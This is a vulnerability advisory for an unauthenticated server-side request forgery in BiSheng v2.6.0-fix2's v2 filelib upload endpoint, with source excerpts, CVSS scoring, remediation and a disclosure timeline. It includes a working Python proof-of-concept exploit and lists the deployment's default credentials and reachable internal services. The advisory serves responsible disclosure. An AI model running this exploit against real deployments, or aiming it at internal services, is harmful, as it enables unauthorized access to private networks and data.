# BiSheng v2.6.0-fix2 unauthenticated /api/v2/filelib SSRF (CWE-918, CVSS 8.6)

## Summary

BiSheng v2.6.0-fix2 exposes an unauthenticated server-side request forgery in POST /api/v2/filelib/file/{knowledge_id}, where the multipart field file_url is passed to the shared async_file_download helper and fetched without any outbound URL validation. The fetch executes before the caller identity is resolved and before the knowledge base is checked, so an anonymous network attacker can make the backend issue requests to arbitrary internal or external addresses, follow redirects, and probe internal-only services even with a nonexistent knowledge id. When a valid knowledge base id is supplied the fetched body is stored, and a logged-in account can read it back, but the anonymous request itself needs no account, cookie, Authorization header, LLM, or embedding model.

## Details

Affected product: BiSheng (dataelement/bisheng) Affected versions: = 2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Patched versions: None (no fixed release identified as of 2026-11-23; v2.6.0-fix3 and v3.0.2 were not tested for this issue; fix3's open_endpoints tree, api/router.py, main.py, and utils/http_middleware.py are byte-identical to fix2 (fix3 is commit 6316b360; fix2 is commit 09b9b4d8)) Package ecosystem: the vulnerable component is the BiSheng backend application (dataelement/bisheng repository); no separate package-registry release is claimed for this issue
Component: OpenAPI v2 filelib router, POST /api/v2/filelib/file/{knowledge_id}, and the shared async_file_download / file_download helpers in core/cache/utils.py
CWE: CWE-918 (primary), CWE-306 (secondary)

ROOT CAUSE

The v2 router is mounted without an authentication dependency, and the file upload endpoint declares no authentication on the route:

    src/backend/bisheng/api/router.py:94
      router_rpc = APIRouter(prefix='/api/v2', )

    src/backend/bisheng/main.py:143-144
      app.include_router(router)
      app.include_router(router_rpc)

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:253-254
      @router.post('/file/{knowledge_id}')
      async def upload_file(

The request-supplied file_url reaches the download helper before any identity or resource check:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:289-302
      if file:
          file_name = file.filename
          if not file_name:
              return resp_500(message='file name must be not empty')
          # Cache Local
          file_path = await sync_func_to_async(save_download_file)(file.file, 'bisheng', file_name)
      else:
          file_path, file_name = await async_file_download(file_url)

      loging_user = await get_default_operator_async()

      db_knowledge = await KnowledgeDao.aquery_by_id(knowledge_id)
      if not db_knowledge:
          raise NotFoundError.http_exception()

The helper fetches any http(s) URL with no host, IP, port, scheme, or redirect validation:

    src/backend/bisheng/core/cache/utils.py:462-478
      async def async_file_download(file_path: str):
          """download file and return path"""

          # Try processing as a local file first (extracted URL Parameters)
          # If the system mounts the storage volume, this will solve the problem directly
          local_candidate = file_path.split('?')[0]
          if os.path.isfile(local_candidate):
              file_name = os.path.basename(local_candidate)
              # Is it included under processing?md5Logic of (Keep original logic)
              file_name = file_name.split('_', 1)[-1] if '_' in file_name else file_name
              return local_candidate, file_name

          # Check if it is standard URL
          if _is_valid_url(file_path):
              http_client = await get_http_client()
              minio_client = await get_minio_storage()
              minio_share_host = minio_client.get_minio_share_host()

    src/backend/bisheng/core/cache/utils.py:487-496
          else:
              r = await http_client.get(url=file_path, data_type="binary")
              if r.status_code != 200:
                  raise ValueError('Check the url of your file; returned status code %s' % r.status_code)
              content_disposition = r.headers.get('Content-Disposition') if r.headers else None
              if content_disposition:
                  filename = unquote(content_disposition).split('filename=')[-1].strip("\"'")
              file_content = r.body
          file_path = save_download_file(file_content, 'bisheng', filename)
          return file_path, filename

The URL validator accepts anything with a scheme and a host:

    src/backend/bisheng/core/cache/utils.py:524-527
      def _is_valid_url(url: str):
          """Check if the url is valid."""
          parsed = urlparse(url)
          return bool(parsed.netloc) and bool(parsed.scheme)

The HTTP client does not disable or re-validate redirects:

    src/backend/bisheng/core/external/http_client/client.py:95-103
      async with client.request(
              method=method,
              url=url,
              headers=headers,
              params=params,
              json=body if isinstance(body, dict) else None,
              data=body if isinstance(body, str) or isinstance(body, bytes) else None,
              **kwargs,
      ) as http_response:

allow_redirects is never passed. aiohttp enables redirects by default (allow_redirects=True, max_redirects=10), so each hop is followed without a new URL policy check. The synchronous twin has the same gap and additionally disables TLS verification: requests.get(file_path, verify=False, stream=True) (src/backend/bisheng/core/cache/utils.py:405).

The middleware does not block token-less requests:

    src/backend/bisheng/utils/http_middleware.py:303
      token = _extract_http_access_token(request)

    src/backend/bisheng/utils/http_middleware.py:323
      if token and not is_exempt:

The token-version and tenant checks run only when a token is present; an anonymous request passes through to the route.

The shipped deployment publishes the backend directly and proxies /api to it:

    docker/docker-compose.yml:85-86
      ports:
        - "7860:7860"

    docker/nginx/conf.d/default.conf:50-52
      location ~ ^(/workspace)?/api(/|$) {
          rewrite ^/workspace(/.*)$ $1 break;
          proxy_pass http://backend_server;

The same download helper also serves authenticated surfaces such as /api/v1/knowledge/process (src/backend/bisheng/knowledge/domain/services/knowledge_service.py:1354) and the chat file input, but the v2 filelib route is the one reachable with no credential at all.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The v2 filelib surface is an internal integration API." The v2 router is included with no authentication dependency (api/router.py:94; main.py:143-144), the shipped compose publishes the backend on 7860, and nginx proxies /api to it. No API key, request signature, network allowlist, or caller identity is required. The endpoint docstring assumption that callers pass only trusted object-store or user-uploaded URLs is not a security control.
- "The knowledge-base lookup gates the request." The fetch at filelib.py:296 runs before get_default_operator_async at line 298 and before KnowledgeDao.aquery_by_id at line 300. In the anonymous test against POST /api/v2/filelib/file/999999 on 2026-11-21, the backend contacted the marker service first and only then returned a business 404; a nonexistent knowledge id still produces the outbound request.
- "_is_valid_url restricts the destination." It checks only that a scheme and a netloc exist (utils.py:524-527). There is no scheme allowlist, no private/loopback/link-local/reserved address filter, no port restriction, and no redirect re-validation. The synchronous path additionally uses verify=False (utils.py:405).
- "The async HTTP client blocks redirects or internal addresses." aiohttp follows redirects by default (allow_redirects=True, max_redirects=10) and the client passes no redirect policy (http_client/client.py:95-103). In the dynamic test a 302 to a second path on the marker service was followed and both hops were received; a container socket-level check showed the backend container as the origin.
- "This is a blind SSRF with no confidentiality impact because the knowledge id is invalid." Blind SSRF still reaches internal-only services — the shipped Elasticsearch, Milvus, MinIO, and OpenFGA services, and cloud metadata endpoints where the host routes link-local — and the response status and timing act as a reachability oracle. A valid knowledge id is not a secret: an already-existing id works, and in a deployment with an embedding model an anonymous POST /api/v2/filelib/ creates one (the tested deployment had an embedding model). An anonymous POST /api/v2/filelib/file/{valid id} was observed to ingest the marker content, and a logged-in account then read it back byte-exactly. The same helper also serves the authenticated /api/v1/knowledge/process and chat file paths.
- "Exploitation requires a secret or a known internal address." The anonymous fetch needs no credential; the attacker supplies the URL. The shipped compose publishes the backend's co-located data services on that network with well-known default credentials or no authentication — MySQL root password "1234" (docker/docker-compose.yml:9), Redis with protected-mode no (docker/redis/redis.conf:111; service at docker-compose.yml:64-68), OpenFGA 8080 (:54), Elasticsearch 9200 (:176), MinIO minioadmin/minioadmin (:207-210), Milvus 19530 (:243) — so the backend reaches them. On a host that routes 169.254.0.0/16, link-local instance metadata is reachable from the backend as well; the benign PoC did not exercise that path. The only additional precondition for content readback is a normal account; the write-side ingest does not require one.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment exposing /api/v2; the shipped compose publishes the backend on 7860 and nginx proxies /api to it.
  - A host reachable from the backend to run the benign marker listener. Set BISHENG_MARKER_HOST accordingly: host.docker.internal for Docker Desktop, the host LAN address for a remote target, or 127.0.0.1 only if the backend runs on the same host.
  - No account, cookie, or Authorization header is required for the anonymous cases.
  - The knowledge id 999999 is intentionally invalid: the fetch occurs before the lookup, so a business 404 response still proves the SSRF.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose default backend image tag is v2.6.0-fix; pin or override it to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.
  - Content readback (not part of this anonymous PoC) additionally needs a logged-in account and a valid knowledge base.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_MARKER_HOST=host.docker.internal
    export BISHENG_MARKER_PORT=18095
    (Windows: use set VAR=value in cmd, or $env:VAR="value" in PowerShell. The script defaults are BISHENG_BASE=http://127.0.0.1:7860, BISHENG_MARKER_HOST=host.docker.internal, and BISHENG_MARKER_PORT=18095, so these can be omitted locally.)

Save the following as poc_bisheng_v2_filelib_ssrf.py, then run:
    python3 poc_bisheng_v2_filelib_ssrf.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated /api/v2/filelib SSRF (CWE-918, CVSS 8.6)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import http.server
import json
import os
import secrets
import threading
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
MARKER_HOST = os.environ.get("BISHENG_MARKER_HOST", "host.docker.internal")
MARKER_PORT = int(os.environ.get("BISHENG_MARKER_PORT", "18095"))
CLOSED_PORT = int(os.environ.get("BISHENG_CLOSED_PORT", "18096"))
TAG = "BISHENG_MARKER_" + secrets.token_hex(6)
HITS = []
LOCK = threading.Lock()


class MarkerHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        with LOCK:
            HITS.append((self.path, self.headers.get("User-Agent", "")))
        if self.path.startswith("/redirect/"):
            suffix = self.path.split("/redirect/", 1)[1]
            self.send_response(302)
            self.send_header("Location", "/target/" + suffix)
            self.end_headers()
            return
        body = ("BISHENG_MARKER_BODY_" + TAG).encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


def multipart(fields):
    boundary = "----BISHENG" + secrets.token_hex(8)
    chunks = []
    for name, value in fields.items():
        chunks.append(("--" + boundary + "\r\n").encode())
        chunks.append(('Content-Disposition: form-data; name="%s"\r\n\r\n' % name).encode())
        chunks.append((value + "\r\n").encode())
    chunks.append(("--" + boundary + "--\r\n").encode())
    return boundary, b"".join(chunks)


def post_file_url(file_url):
    boundary, body = multipart({"file_url": file_url})
    req = urllib.request.Request(
        BASE + "/api/v2/filelib/file/999999",
        data=body,
        method="POST",
    )
    req.add_header("Content-Type", "multipart/form-data; boundary=" + boundary)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()


def business_code(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace")).get("status_code")
    except Exception:
        return None


def show(label, status, raw):
    print("[*] %s: HTTP %s business_status_code %s" % (label, status, business_code(raw)))
    print("    " + raw.decode("utf-8", "replace")[:200].replace("\n", " "))


def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", MARKER_PORT), MarkerHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    print("[*] benign marker listener on 0.0.0.0:%d, tag %s" % (MARKER_PORT, TAG))
    if MARKER_HOST in ("127.0.0.1", "localhost"):
        print("[*] note: 127.0.0.1 only works if the target runs on this host")
    try:
        status, raw = post_file_url("http://%s:%d/ssrf/%s" % (MARKER_HOST, MARKER_PORT, TAG))
        show("A anonymous SSRF, nonexistent KB", status, raw)

        status, raw = post_file_url("http://%s:%d/redirect/%s" % (MARKER_HOST, MARKER_PORT, TAG))
        show("B anonymous SSRF following 302", status, raw)

        status, raw = post_file_url("not-a-url")
        show("C negative invalid URL", status, raw)

        status, raw = post_file_url("http://%s:%d/closed/%s" % (MARKER_HOST, CLOSED_PORT, TAG))
        show("D negative closed port", status, raw)

        time.sleep(1)
        with LOCK:
            hits = list(HITS)
        print("[*] marker hits (%d):" % len(hits))
        for path, user_agent in hits:
            print("    path=%s user-agent=%s" % (path, user_agent))
        print("[*] expected: /ssrf/%s hit, /redirect/%s and /target/%s hit," % (TAG, TAG, TAG))
        print("    and no marker traffic for cases C or D")
    finally:
        server.shutdown()
        server.server_close()
        print("[*] marker listener stopped; no accounts, cookies, or tokens were used")


if __name__ == "__main__":
    main()
```

Expected result:
  - A returns HTTP 200 with envelope status_code 404 ("This resource does not exist"); the marker listener records GET /ssrf/BISHENG_MARKER_<tag> with user-agent aiohttp-client. This is the SSRF: the backend request happened before the knowledge-base lookup failed.
  - B returns HTTP 200 with business status_code 404; the marker records both /redirect/BISHENG_MARKER_<tag> and /target/BISHENG_MARKER_<tag>, proving the backend follows a 302 without re-validating the destination. In total this script records three in-memory marker hits (/ssrf/<tag>, /redirect/<tag>, /target/<tag>).
  - C returns HTTP 200 with business status_code 500 ("File path not-a-url is not a valid file or url"); no marker traffic.
  - D returns HTTP 200 with business status_code 500 ("Check the url of your file; returned status code 500"); no marker traffic.
  - These are the outputs of this four-case script; it has no separate marker-log control entry (negative cases C and D are in-memory only) and writes no marker log file (hits are kept in memory and printed at exit). A separate full re-verification script on 2026-11-21 produced the /ssrf hit at 20:00:32 (user-agent aiohttp-client) and the redirect hits at 20:00:32, with 4 evidence entries and 1 control entry in its own marker log. A separate adversarial script at 20:05:14 reproduced the anonymous SSRF, the 302 follow, and the negative controls with 6 evidence entries and 2 control entries and showed a container socket-level origin check. The authenticated readback chain (login required) stored the marker body and returned it byte-exactly; that step is documented separately and is not part of this anonymous PoC.

Cleanup:
  - The script stops the marker listener in a finally block; it writes no marker log file (hits are kept in memory and printed at exit).
  - No account, cookie, Authorization header, or business record is created by cases A-D: the knowledge id is invalid, so no knowledge-file row is written. Cases A and B return business status_code 404 after the outbound fetch; cases C and D return business status_code 500 and produce no marker traffic.
  - This script does not auto-remove the backend cache copy of the benign marker body that a successful fetch may leave; locate it by the unique BISHENG_MARKER_ name and remove it manually.
  - The marker content is a fixed benign string; no real internal service is contacted.

## Impact

Vulnerability class: server-side request forgery (CWE-918) on an unauthenticated API endpoint; the missing authentication (CWE-306) is what makes the sink reachable anonymously.

Who is affected: deployments that expose the /api/v2 router with the shipped configuration. The v2 router has no authentication dependency, and the backend is published on 7860 by the shipped compose and proxied at /api by nginx, so the exposure applies to default deployments, not only to hardened or misconfigured ones.

Attacker capabilities:
  - Make the backend issue HTTP(S) requests to arbitrary hosts and ports reachable from the server, including loopback, private, and link-local addresses, and cloud metadata endpoints where the host routes 169.254.0.0/16.
  - Follow redirects to a second destination without any new policy check.
  - Use response status and timing as a reachability oracle for internal-only services (Elasticsearch, Milvus, MinIO, OpenFGA, admin ports, and metadata where reachable).
  - With a valid knowledge id, cause the fetched body to be persisted in object storage and in a knowledge-file record; a logged-in account can then retrieve it.
  - The anonymous fetch requires no account, cookie, Authorization header, LLM, or embedding model; only the readback step needs a normal account.

CVSS 3.1: 8.6 (High) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
  AV:N  the v2 route is reachable over the network (shipped compose 7860:7860; nginx /api proxy)
  AC:L  the URL is supplied by the caller and the fetch is unconditional; no special conditions are required
  PR:N  no credentials are required; the fetch precedes the identity and knowledge-base checks
  UI:N  no other user interaction is required
  S:C   the request crosses into the backend's internal network and reaches services outside the API's security scope
  C:H   internal service responses can be read (and persisted for readback); the attacker chooses the target, and the shipped compose reaches MySQL/Redis/OpenFGA/Elasticsearch/MinIO/Milvus with default credentials (docker-compose.yml:9,54,176,207-210,243; docker/redis/redis.conf:111); link-local metadata is reachable where the host routes 169.254.0.0/16 (not exercised by the benign PoC)
  I:N   the anonymous core is a read/forwarding primitive; persistence is scored in the alternative below
  A:N   the attack does not stop the service

Scope note: S:C is used because the backend acts as a proxy into a network segment and a set of services that the anonymous caller cannot reach directly; scoring S:U treats the API and the internal network as one scope and gives 7.5.

Alternative scoring:
  - If the internal services are treated as the same security scope as the API, S:U gives CVSS 3.1 7.5 (High) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N).
  - If the anonymous ingest path (valid knowledge id, stored content) is scored with a limited integrity impact, I:L with S:C gives CVSS 3.1 9.3 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N); the primary stays 8.6 because the anonymous core is a read primitive.
  - If only low-sensitivity metadata is assumed reachable, C:L gives CVSS 3.1 5.8 (Medium) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N); this is not the primary because the backend network reaches the shipped co-located services with default credentials or no authentication (MySQL "1234" at docker-compose.yml:9, MinIO minioadmin at :207-210, Redis protected-mode no at docker/redis/redis.conf:111) and, on a host that routes 169.254.0.0/16, link-local metadata (not exercised by the benign PoC).

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified as of 2026-11-23; v2.6.0-fix3 and v3.0.2 were not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N` |
| **Score** | `8.6` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 0.560000; Impact (S:C) = 7.52 x (ISS - 0.029) - 3.25 x (ISS - 0.02)^15 = 3.992805; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(min(1.08 x (3.992805 + 3.887043), 10)) = 8.6.

## Remediation

1. Enforce authentication and authorization on the v2 filelib router (and the other v2 routers) before any handler logic executes.
2. Add an outbound URL policy in async_file_download and file_download: http/https scheme allowlist, resolve the host and reject loopback, private, link-local, and reserved address ranges, restrict ports, and re-validate on every redirect hop.
3. Remove verify=False on the synchronous path and set an explicit redirect policy.
4. Resolve the caller identity and verify that the target knowledge base exists and is writable by the caller before performing any fetch.
5. Do not persist fetched remote content (object-store write, knowledge-file row) unless the URL passed the egress policy; consider routing outbound fetches through a dedicated egress proxy with an allowlist.
6. Restrict the /api/v2 surface at the gateway until authentication is enforced.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-918 | Server-Side Request Forgery | Primary weakness: the root cause described in Details. |
| 2 | CWE-306 | Missing Authentication for Critical Function | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-24 | Reported privately to the vendor (GitHub Security Advisory GHSA-wj4v-x853-h6rq) |
| 2026-12-09 | This advisory published (vendor's 10-business-day response window expired 2026-12-08 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2947](https://github.com/dataelement/bisheng/issues/2947)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
